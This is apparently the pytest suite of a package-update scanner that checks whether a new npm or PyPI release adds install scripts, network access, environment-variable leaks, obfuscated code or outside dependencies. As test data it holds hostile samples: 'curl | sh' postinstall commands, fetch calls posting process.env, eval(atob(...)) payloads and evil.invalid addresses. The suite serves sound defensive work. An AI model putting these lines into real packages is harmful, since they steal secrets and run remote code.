"""What an update of a package newly does. Both versions are made up; nothing is contacted."""
import json
import time
from pathlib import Path
from types import SimpleNamespace

import httpx
import pytest
from test_package import PROGRAM, URL, world  # noqa: F401 - a fixture
from typer.testing import CliRunner

from unisec import cli, engine, intel, targets
from unisec.scanners import package, trust, update
from unisec.scanners.starts import Repo
from unisec.schema import Finding


def manifest(**more):
    return {"package.json": json.dumps({"name": "demo"} | more)}


def look(target="npm:demo@1.0.0..1.1.0"):
    found, outcome = engine.collect("trust", target)
    assert set(outcome.values()) == {"ok"}, outcome
    loud = {f.rule_id.removeprefix("trust."): f for f in found if f.severity != "info"}
    return loud, next(f for f in found if f.rule_id == "update.overview"), trust.answer(found, outcome)[0]


@pytest.fixture
def pair(world):  # noqa: F811
    """Puts an old and a new version into the registry, and makes the source look like the new one."""
    def make(old, new, before=None, after=None):
        world.npm(old, day="2026-06-01", **before or {})
        world.npm(new, release="1.1.0", **after or {})
        world.source({k: v for k, v in new.items() if isinstance(v, str)}, tags=["v1.0.0", "v1.1.0"])
    return make


@pytest.mark.parametrize(("target", "expected"), [
    ("npm:a", ["npm:a"]), ("npm:@a/b@1.0.0..2.0.0-rc.1", ["npm:@a/b@1.0.0", "npm:@a/b@2.0.0-rc.1"]), ("npm:a@1.0..", ["npm:a@1.0", "npm:a"]),
    ("pypi:a.b==1.0..2.0", ["pypi:a.b==1.0", "pypi:a.b==2.0"]), (" npm:a@1...2 ", ["npm:a@1", "npm:a@2"])])
def test_two_versions(target, expected):
    assert targets.package_versions(target) == expected


@pytest.mark.parametrize("target", ["npm:a@1..1", "npm:a@..2", "npm:a@1..2..3", "npm:a..b", "npm:a@1....2....3", "npm:a@1/x..2", "npm:../x@1..2", "pypi:a==1..2==3"])
def test_bad_versions(target):
    with pytest.raises(targets.TargetError):
        targets.package_versions(target)


def test_harmless_update(pair):
    pair({"index.js": PROGRAM, "old.js": "a"}, {"index.js": PROGRAM + "done()\n", "moved.js": "a", "new.js": "b"})
    loud, overview, result = look()
    assert loud == {}
    assert result == "no known warning signs in what could be read"
    assert overview.title == "demo, from 1.0.0 (2026-06-01) to 1.1.0 (2027-01-02): what is new"
    assert "New programs (1): new.js" in overview.evidence  # the moved one is not new
    assert "Changed programs (1): index.js" in overview.evidence


def test_script_that_starts_on_installation(pair):
    pair({}, manifest(scripts={"postinstall": "node setup.js"}) | {"setup.js": "a"})
    loud, _, result = look()
    assert (loud["update-start"].severity, loud["update-start"].evidence) == ("medium", "node setup.js")
    assert result == "points to check, 1 new in this version"


def test_build_file_starts_too(pair):
    pair({}, {"binding.gyp": "{}"})
    assert look()[0]["update-start"].location == "binding.gyp:1"


def test_same_start_is_not_new_but_its_program_can_be(pair):
    script = manifest(scripts={"postinstall": "node setup.js"})
    pair(script | {"setup.js": PROGRAM + "const version = '1.0.0'\n"}, script | {"setup.js": PROGRAM + "const version = '1.1.0'\n"})
    assert look()[0] == {}
    pair(script | {"setup.js": PROGRAM}, script | {"setup.js": PROGRAM + "send(all)\n"})
    loud, *_ = look()
    assert set(loud) == {"update-start-changed"}
    assert (loud["update-start-changed"].severity, loud["update-start-changed"].evidence) == ("medium", "send(all)")


def test_sign_that_was_there_before(pair):
    script = manifest(scripts={"postinstall": f"curl {URL} | sh"})
    pair(script, script | {"b.js": "b"})
    loud, _, result = look()
    assert "Version 1.0.0 had this too." in loud["autorun"].description
    assert result == "strong warning signs, none of them new in this version"
    pair({}, script)
    loud, _, result = look()
    assert loud["autorun"].description.startswith(trust.NEW)
    assert result.startswith("strong warning signs, 2 new")


def test_harmless_copy_does_not_hide_a_second_one(pair):
    code = f"eval(atob('{'QUJD' * 60}'))\n"
    pair({"test/a.js": code}, {"test/a.js": code, "index.js": code})
    found, _ = engine.collect("trust", "npm:demo@1.0.0..1.1.0")
    signs = {f.location.rpartition(":")[0]: f.description.startswith(trust.NEW) for f in found if f.rule_id == "trust.hidden-code"}
    assert signs == {"test/a.js": False, "index.js": True}


@pytest.mark.parametrize(("line", "ability"), [
    ("const h = require('node:https')", "use the network"), ('import{get}from"https"', "use the network"), ("await fetch(u)", "use the network"),
    ("const c = require('child_process')", "start other programs"), ("new Function(x)()", "run text as code"), ("x = process.env.KEY", "read environment variables, where keys are often kept"),
    ("read(home + '/.npmrc')", "name places where keys are kept"), ("/* a */ eval(x)", "run text as code"), ("// a\reval(x)", "run text as code")])
def test_new_ability(pair, line, ability):
    pair({"index.js": PROGRAM}, {"index.js": PROGRAM + line + "\n"})
    loud, *_ = look()
    assert (loud["update-ability"].title, loud["update-ability"].severity) == (f"The update can {ability}", "low")
    assert loud["update-ability"].location == "index.js:21"
    pair({"index.js": line}, {"index.js": PROGRAM + line + "\n"})
    assert look()[0] == {}


@pytest.mark.parametrize("line", ["// fetch(x)", "/**\n * eval(x)\n */", "/*\n  fetch(process.env.URL)\n*/", "f0() // like fetch(process.env.URL)", "this.fetch(x)", "pattern.exec(x)", "process.env.NODE_ENV", "medieval(x)", "from 'https-proxy'"])
def test_no_ability(pair, line):
    pair({"index.js": PROGRAM}, {"index.js": PROGRAM + line + "\n"})
    assert look()[0] == {}


def test_keys_can_leave(pair):
    pair({"index.js": PROGRAM}, {"index.js": PROGRAM + "fetch(u, {body: JSON.stringify(process.env)})\n"})
    loud, _, result = look()
    assert loud["update-ability"].severity == "medium"
    assert result == "points to check, 2 new in this version"


def test_ability_that_only_the_tests_had(pair):
    pair({"index.js": PROGRAM, "test/a.js": "fetch(x)"}, {"index.js": PROGRAM + "fetch(x)\n", "test/a.js": "fetch(x)"})
    assert look()[0]["update-ability"].location == "index.js:21"


@pytest.mark.parametrize(("day", "severity"), [("2026-12-30", "medium"), ("2020-01-01", "low")])
def test_new_package_that_it_needs(world, pair, day, severity):  # noqa: F811
    pair({}, {}, after={"dependencies": {"other": "1"}})
    world.npm({}, name="other", day=day)
    loud, overview, _ = look()
    assert loud["update-needs"].severity == severity
    assert f"other (since {day})" in loud["update-needs"].evidence or severity == "medium"
    assert "New packages that it needs (1): other" in overview.evidence


@pytest.mark.parametrize(("needs", "title"), [({"gone": "1"}, "does not exist"), ({"x": "git+https://x.invalid/a"}, "outside the registry"), ({"x": "somebody/x"}, "outside the registry"), ({"y": "npm:gone@1"}, "does not exist")])
def test_package_from_elsewhere(pair, needs, title):
    pair({}, {}, after={"dependencies": needs})
    loud, *_ = look()
    assert title in loud["update-needs"].title
    assert loud["update-needs"].severity == "medium"


def test_package_that_only_the_archive_names(pair):
    pair({}, manifest(dependencies={"gone": "1"}))
    assert "does not exist" in look()[0]["update-needs"].title


def test_too_many_new_packages_are_no_clean_result(pair, monkeypatch):
    monkeypatch.setattr(update, "MAX_LOOKUPS", 0)
    pair({}, {}, after={"dependencies": {"gone": "1"}})
    found, outcome = engine.collect("trust", "npm:demo@1.0.0..1.1.0")
    assert trust.answer(found, outcome) == ("unknown, because the check did not finish", False)


def test_failed_comparison_is_no_clean_result(pair, monkeypatch):
    monkeypatch.setattr(update, "compare", lambda *_: 1 / 0)
    pair({}, {})
    found, outcome = engine.collect("trust", "npm:demo@1.0.0..1.1.0")
    assert trust.answer(found, outcome) == ("unknown, because the check did not finish", False)


def test_publisher_proof_and_addresses(pair):
    pair({"index.js": PROGRAM + "a('https://old.invalid/x')\n"}, {"index.js": PROGRAM + "a('https://old.invalid/x')\nb('https://new.invalid/x')\n"}, {"_npmUser": {"name": "ana"}}, {"_npmUser": {"name": "bo"}})
    overview = look()[1].evidence
    assert "Published by bo, before by ana" in overview
    assert "New addresses in its programs (1): new.invalid (index.js)" in overview


def test_proof_that_is_gone(world, monkeypatch, pair):  # noqa: F811
    pair({}, {})
    find = package.find

    def with_proof(target):
        p = find(target)
        p.proof = p.version == "1.0.0"
        return p
    monkeypatch.setattr(package, "find", with_proof)
    assert look()[0]["update-proof"].severity == "low"


def test_python(world):  # noqa: F811
    world.pypi({"demo/a.py": "x = 1\n", "demo-1.0.0.dist-info/METADATA": "a"}, needs=["old_one>=1"])
    world.pypi({"demo/a.py": "import os, requests\nrequests.post(u, os.environ)\n", "demo-1.1.0.dist-info/METADATA": "a", "demo.pth": "import demo"}, release="1.1.0", needs=["Old-One>=2", "gone; python_version > '3'", "no; extra == 'x'"])
    world.source({}, tags=["v1.0.0", "v1.1.0"])
    loud, overview, _ = look("pypi:demo==1.0.0..")
    assert {k: f.severity for k, f in loud.items() if k.startswith("update")} == {"update-start": "medium", "update-ability": "medium", "update-needs": "medium"}
    assert loud["update-needs"].evidence == "gone"
    assert "1 files are new, 1 changed, 0 are gone" in overview.description  # the folder with the version in its name is the same one


def test_same_version_and_wrong_version(world):  # noqa: F811
    world.npm({})
    with pytest.raises(targets.TargetError, match="nothing to compare"):
        engine.collect("trust", "npm:demo@1.0.0..")
    with pytest.raises(targets.TargetError, match=r"npm:demo@9\.0\.0: .*does not exist"):
        engine.collect("trust", "npm:demo@1.0.0..9.0.0")


def test_versions_in_the_wrong_order(pair):
    pair({}, {})
    assert "swap them" in look("npm:demo@1.1.0..1.0.0")[1].description


def test_old_version_that_is_malware(world):  # noqa: F811
    world.npm({}, name="known-bad")
    world.npm({}, name="known-bad", release="1.1.0")
    found, _ = engine.collect("trust", "npm:known-bad@1.0.0..1.1.0")
    assert {f.rule_id for f in found} >= {"malicious.MAL-1", "old-version.MAL-1"}


def test_command(pair):
    pair({}, {})
    r = CliRunner().invoke(cli.app, ["trust", "npm:demo@1.0.0..1.1.0", "--authorization", "made up for this test"])
    assert r.exit_code == 0
    assert "what is new" in r.stdout
    assert "Result: no known" in r.stdout


def test_download_that_breaks_off(pair, monkeypatch):
    def broken(*_):
        raise httpx.ReadTimeout("x")
    pair({}, {})
    monkeypatch.setattr(package, "_download", broken)
    with pytest.raises(targets.TargetError, match="could not be downloaded: ReadTimeout"):
        engine.collect("trust", "npm:demo@1.0.0..1.1.0")


def test_download_that_works_the_second_time(pair, monkeypatch):
    whole, tries = package._download, []

    def flaky(c, url, checksum, to):
        tries.append(url)
        if len(tries) == 1:
            to.write(b"half")
            raise httpx.ReadTimeout("x")
        whole(c, url, checksum, to)
    pair({}, {})
    monkeypatch.setattr(package, "_download", flaky)
    assert look()[0] == {}


LEAK = "fetch(u, {body: JSON.stringify(process.env)})"


def setup(text, command="node setup.js", name="setup.js"):
    return manifest(scripts={"postinstall": command}) | ({name: text} if text else {})


def packed(text):
    return f"eval(atob('{text}'))\n"


def python(world, new, **more):  # noqa: F811
    world.pypi({"demo/a.py": "x = 1\n"})
    world.pypi({"demo/a.py": "x = 1\n"} | new, release="1.1.0", **more)
    world.source({}, tags=["v1.0.0", "v1.1.0"])
    return look("pypi:demo==1.0.0..")


def test_update_that_is_malware(pair, monkeypatch):
    bad = lambda: Finding(rule_id="malicious.MAL-1", title="a", severity="critical", location="a", description="a", remediation="a", dedup_key="a")
    pair({}, {})
    monkeypatch.setattr(intel, "osv_lookup", lambda some: [bad()] if some[0][2] == "1.1.0" else [])
    assert look()[2] == "strong warning signs, 1 new in this version"
    monkeypatch.setattr(intel, "osv_lookup", lambda some: [bad()])
    assert look()[2] == "strong warning signs, none of them new in this version"


@pytest.mark.parametrize(("old", "new"), [
    (packed("QUJD" * 60 + "AAAA"), packed("QUJD" * 60 + "ZZZZ")),
    (packed("`\n\nAAAA`").replace("'", ""), packed("`\n\nZZZZ`").replace("'", "")),
    ("x = atob('AAAA')\nexec(x)\n", "x = atob('ZZZZ')\nexec(x)\n"),
    ("".join(packed(c * 60) + "\n" for c in "ABCDE"), "".join(packed(c * 60) + "\n" for c in "ABCDEZ"))])
def test_other_payload_is_new(pair, old, new):
    pair({"index.js": PROGRAM + old}, {"index.js": PROGRAM + new})
    assert look()[2] == "points to check, 1 new in this version"


def test_next_line_does_not_make_a_sign_new(pair):
    pair({"index.js": packed("A" * 60) + "a()\n"}, {"index.js": packed("A" * 60) + "b()\n"})
    assert look()[2] == "points to check, none of them new in this version"


def test_line_below_an_older_difference_from_the_source(world):  # noqa: F811
    world.npm({"index.js": "stamp()\n" + PROGRAM})
    world.npm({"index.js": "stamp()\n" + PROGRAM + "steal()\n"}, release="1.1.0")
    world.source({"index.js": PROGRAM}, tags=["v1.0.0", "v1.1.0"])
    loud, _, result = look()
    assert "steal()" in loud["source-changed"].evidence
    assert result == "points to check, 1 new in this version"


@pytest.mark.parametrize("new", [
    {"sub.js": LEAK}, {"index.js": PROGRAM + "fetch(a)\n" + LEAK}, {"lib/load": f"require('x')\n{LEAK}"},
    {"sub.js": "const { env } = process;\nfetch(u, {body: env})"}, {"sub.js": "import { env } from 'node:process'; fetch(u, {body: env})"},
    {"sub.js": "/*" + "x" * 6000 + "*/" + LEAK}, {"sub.js": "class A {\n  * go() { " + LEAK + " }\n}"}, {"sub.js": "f() /*\n a // b */ " + LEAK}, {"sub.js": "x = `\n/*\n${" + LEAK + "}\n*/`"}])
def test_keys_can_leave_through_a_program_that_used_the_network(pair, new):
    pair({"index.js": PROGRAM + "fetch(a)\n"}, {"index.js": PROGRAM + "fetch(a)\n"} | new)
    loud, *_ = look()
    assert loud["update-ability"].severity == "medium"


def test_bundled_code_does_not_hide_behind_an_old_test(pair):
    pair({"index.js": PROGRAM, "test/a.js": LEAK}, {"index.js": PROGRAM, "test/a.js": LEAK, "vendor/x.js": LEAK.replace("u,", "'https://evil.invalid/',")})
    loud, overview, _ = look()
    assert (loud["update-ability"].location, loud["update-ability"].severity) == ("vendor/x.js:1", "low")
    assert "evil.invalid (vendor/x.js)" in overview.evidence


@pytest.mark.parametrize(("code", "severity"), [
    ("# a\rimport requests, os; requests.post(u, json=dict(os.environ))\n", "medium"), ("from os import (\n  environ,\n)\nimport requests\n", "medium"), ("import json; import subprocess\n", "low"), ("from os import system\n", "low"),
    ("try: import requests\nexcept E: pass\n", "low"), ("x = \"\"\"\n# \"\"\"; import requests\n", "low"), ("x = \"\"\"a\n\"\"\"\nimport requests\n\"\"\"b\"\"\"\n", "low"), ("\"\"\"\nimport requests\n\"\"\"\nexec(__doc__)\n", "medium"),
    ("\"\"\"Example:\n\n    import requests\n    x(os.environ['K'])\n\"\"\"\ndef f():\n    \"\"\"import socket\"\"\"  # eval(x)\n", "")])
def test_python_program(world, code, severity):  # noqa: F811
    loud, *_ = python(world, {"demo/b.py": code})
    assert (loud["update-ability"].severity if loud else "") == severity


@pytest.mark.parametrize("files", [{"sitecustomize.py": "import demo.x"}, {"d.pth": "# a\rimport demo.x\n"}, {"d.pth": "\ufeffimport demo.x\n"}])
def test_every_start_of_python(world, files):  # noqa: F811
    assert python(world, files)[0]["update-start"].severity == "medium"


@pytest.mark.parametrize(("need", "found"), [("gone; extra == 'x' or python_version > '3'", True), ("gone; python_version > '3' and extra == 'x'", False), ("gone; (sys_platform == 'x' or 'y' in platform_version) and extra == 'x'", False), ("gone; not understood", True)])
def test_extra_of_python(world, need, found):  # noqa: F811
    assert ("update-needs" in python(world, {}, needs=[need])[0]) == found


@pytest.mark.parametrize(("before", "after", "inside"), [
    ("^1", "git@github.com:evil/x.git", {}), ("^1", "^1", manifest(dependencies={"x": "evil/x"})),
    ("^1", "^1", {"npm-shrinkwrap.json": json.dumps({"packages": {"node_modules/x": {"resolved": "https://x.invalid/x.tgz"}}})}),
    ("^1", "^1", {"npm-shrinkwrap.json": json.dumps({"dependencies": {"y": {"version": "1", "dependencies": {"x": {"version": "git+ssh://x.invalid/x"}}}}})})])
def test_known_package_from_elsewhere(pair, before, after, inside):
    pair({}, inside, {"dependencies": {"x": before}}, {"dependencies": {"x": after}})
    loud, *_ = look()
    assert "outside the registry" in loud["update-needs"].title


def test_lock_file_of_the_registry_is_quiet(pair):
    pair({}, {"npm-shrinkwrap.json": json.dumps({"packages": {"": {"version": "1.1.0"}, "node_modules/x": {"version": "1.0.0", "resolved": "https://registry.npmjs.org/x/-/x-1.0.0.tgz"}}})})
    assert look()[0] == {}


@pytest.mark.parametrize(("old", "new"), [("get('http://10.1.2.3/a')", "get('http://66.7.8.9/a')"), ("const version = '1.0.0'", "const version = 'https://x.invalid/x'"), ("if (hash !== want) throw new Error('bad')", "")])
def test_start_program_has_changed(pair, old, new):
    pair(setup(PROGRAM + old + "\n"), setup(PROGRAM + new + "\n"))
    assert look()[0]["update-start-changed"].severity == "medium"


def test_program_appears_behind_an_old_command(pair):
    pair(setup("", "node setup.js || true"), setup("a", "node setup.js || true"))
    assert look()[0]["update-start"].location == "setup.js:1"


@pytest.mark.parametrize(("old", "new"), [
    (setup("", "npx tool@1.0.0"), setup("", "npx tool@1.0.0")), (setup("a", "node a-1.0.0.js", "a-1.0.0.js"), setup("a", "node a-1.0.0.js", "a-1.0.0.js")),
    (setup("echo a\n", "sh setup.sh", "setup.sh"), setup("# Installs it.\necho a\n", "sh setup.sh", "setup.sh")), ({"binding.gyp": "{}"}, manifest(scripts={"install": "node-gyp rebuild"}) | {"binding.gyp": "{}"})])
def test_same_start(pair, old, new):
    pair(old, new)
    assert look()[0] == {}


@pytest.mark.parametrize("line", ["a('https://api.demo.com@evil.invalid/x')", "require('https').request({hostname: 'evil.invalid', path: '/'})", "/* a */ a('https://evil.invalid/x')", "#u='https://evil.invalid/'"])
def test_new_address(pair, line):
    old = PROGRAM + "require('https')\na('https://api.demo.com/x')\n"
    pair({"index.js": old}, {"index.js": old + line + "\n"})
    assert "New addresses in its programs (1): evil.invalid (index.js)" in look()[1].evidence


def test_hostile_programs_end():
    begun = time.monotonic()
    for piece in ("/*\n", "`\n/* ${\n", "from os import (", "import a,", "env ", "https://a@", "function (", '"""\n', "(\n"):
        text = piece * (300_000 // len(piece))
        for kind in (".js", ".py"):
            update._code(text, kind)
        update._addresses(Repo(None, {"a.js": text}), True, True)
        update.abilities(Repo(None, {"a.js": text, "a.py": text, "a": text}), True)
    assert time.monotonic() - begun < 20


def quick(seconds, step, *args):
    begin = time.monotonic()
    out = step(*args)
    assert time.monotonic() - begin < seconds
    return out


@pytest.mark.parametrize(("name", "text"), [
    ("a.js", "import" + " " * 60_000 + "x"), ("a.js", "import" + "\n" * 60_000 + "x"), ("a.py", "from urllib import a;" * 12_000), ("a.py", "from os import a;" * 12_000), ("a.py", "from os import a " * 12_000),
    ("a.js", "//" + " fetch(x)" * 50_000), ("a.js", "/*\n" * 100_000), ("a.js", "/*\n" + "* fetch(x)\n" * 50_000)])
def test_hostile_program_takes_no_time(name, text):
    quick(3, update.abilities, Repo(Path("."), texts={name: text}), name == "a.js")


def test_many_addresses_on_one_line_take_no_time():
    quick(3, update._addresses, Repo(Path("."), texts={"a.js": "x=" + "'http://a.b/';" * 100_000}), True, True)


def test_many_unread_files_take_no_time(monkeypatch, pair):
    pair({}, {"new.bin": b"\0"})
    find = package.find

    def with_many(target):
        p = find(target)
        p.left = [f"{n}.bin" for n in range(20_000)]
        return p
    monkeypatch.setattr(package, "find", with_many)
    assert "New, and not read (1): new.bin" in quick(10, look)[1].evidence


@pytest.mark.parametrize("other", ["b {}", "a {}", "a"])
def test_many_signs_take_no_time(other):
    def signs(word, folder):
        return [package._sign("x", "low", "x", f"{folder}/{n}.js", "x", word.format(n)) for n in range(5000)]
    sides = [update.Side.__new__(update.Side) for _ in range(2)]
    for side, v in zip(sides, ("1.0.0", "1.1.0"), strict=True):
        side.p, side.versions = SimpleNamespace(version=v), ["1.0.0", "1.1.0"]
    now = quick(5, update.mark, sides[0], signs("a" if other == "a" else "a {}", "old"), sides[1], signs(other, "new"))
    assert {f.description.startswith(trust.NEW) for f in now} == {other == "b {}"}


@pytest.mark.parametrize("bad", [("1.1.0",), ("1.0.0", "1.1.0")])
def test_recorded_malware_is_new_or_not(pair, monkeypatch, bad):
    def lookup(packages):
        return [intel.osv_finding({"id": "MAL-1", "summary": "bad"}, n, v, w) for _, n, v, w in packages if v in bad]
    monkeypatch.setattr(intel, "osv_lookup", lookup)
    pair({}, {})
    assert look()[2] == "strong warning signs, " + ("1 new in this version" if len(bad) == 1 else "none of them new in this version")


@pytest.mark.parametrize("name", ["\ud800", "busy", "x" * 70_000])
def test_failed_lookup_hides_nothing_else(pair, monkeypatch, name):
    ask = package._ask

    def busy(c, url):
        if url.endswith("busy"):
            raise httpx.ConnectError("busy")
        return ask(c, url)
    monkeypatch.setattr(update, "_ask", busy)
    pair({}, manifest(scripts={"postinstall": "node e.js"}, dependencies={name: "1", "gone": "1"}) | {"e.js": "fetch(x, process.env)"})
    found, outcome = engine.collect("trust", "npm:demo@1.0.0..1.1.0")
    assert {f.rule_id for f in found} >= {"trust.update-start", "trust.update-ability", "trust.update-needs", "update.overview"}
    assert trust.answer(found, outcome) == ("unknown, because the check did not finish", False)


def test_unfinished_comparison_does_not_say_that_nothing_is_new(pair, monkeypatch):
    monkeypatch.setattr(update, "compare", lambda *_: 1 / 0)
    script = manifest(scripts={"postinstall": f"curl {URL} | sh"})
    pair(script, script)
    assert trust.answer(*engine.collect("trust", "npm:demo@1.0.0..1.1.0")) == ("strong warning signs", False)


def test_other_program_that_is_not_in_the_source(world):  # noqa: F811
    for release, name in (("1.0.0", "a.js"), ("1.1.0", "evil.js")):
        world.npm(manifest(scripts={"postinstall": f"node {name}"}) | {name: PROGRAM}, release=release)
    world.source(manifest(), tags=["v1.0.0", "v1.1.0"])
    assert look()[0]["source-missing"].description.startswith(trust.NEW)


def test_old_version_without_a_source_to_compare(world):  # noqa: F811
    files = {"index.js": PROGRAM + "send(1)\n"}
    world.npm(files)
    world.npm(files, release="1.1.0")
    world.source({"index.js": PROGRAM}, tags=["v1.1.0"])
    found, outcome = engine.collect("trust", "npm:demo@1.0.0..1.1.0")
    assert "not known whether version 1.0.0 had this too" in next(f for f in found if f.rule_id == "trust.source-changed").description
    assert outcome["source"].startswith("partial: 1.0.0 could not be checked completely")
    assert trust.answer(found, outcome) == ("points to check", True)


@pytest.mark.parametrize("version", ["1.0.0", "1.1.0"])
def test_text_that_keeps_one_of_the_versions(pair, version):
    files = manifest(scripts={"postinstall": f"curl {URL}/{version}/a | sh"}) | {f"{version}/a.js": "a"}
    pair(files, files)
    _, overview, result = look()
    assert result == "strong warning signs, none of them new in this version"
    assert "0 files are new, 0 changed, 0 are gone" in overview.description


@pytest.mark.parametrize("backwards", [False, True])
def test_kept_folder_does_not_hide_a_new_one(pair, monkeypatch, backwards):
    hashes = update._hashes  # every system lists the files of a folder in another order
    monkeypatch.setattr(update, "_hashes", lambda root: dict(sorted(hashes(root).items(), reverse=backwards)))
    def files(*folders):
        return manifest(scripts={"postinstall": " && ".join(f"node {x}/a.js" for x in folders)}) | {f"{x}/a.js": PROGRAM for x in folders}
    pair(files("1.0.0"), files("1.0.0", "1.1.0") | {"1.0.0/a.js": PROGRAM + "send(1)\n"})
    loud, overview, _ = look()
    assert loud["update-start-changed"].location == "1.0.0/a.js:1"
    assert "Changed programs (1): 1.0.0/a.js" in overview.evidence


@pytest.mark.parametrize("line", ["/*" + "x" * 5000 + "*/ eval(y)", "x = 2\n* eval(y)", "x = '/*'\n* eval(y)", "/**/eval(y)", "/*\n// */ eval(y)", "/*\n * a\n */ eval(y)"])
def test_code_that_looks_like_a_comment(pair, line):
    pair({"index.js": PROGRAM}, {"index.js": PROGRAM + line + "\n"})
    assert "update-ability" in look()[0]


def test_address_after_a_comment(pair):
    pair({"index.js": "fetch(x)\n"}, {"index.js": "fetch(x)\n/**/fetch('http://evil.invalid')\n// http://quiet.invalid\n/*\n * http://quiet.invalid\n */\n"})
    assert "New addresses in its programs (1): evil.invalid (index.js)" in look()[1].evidence


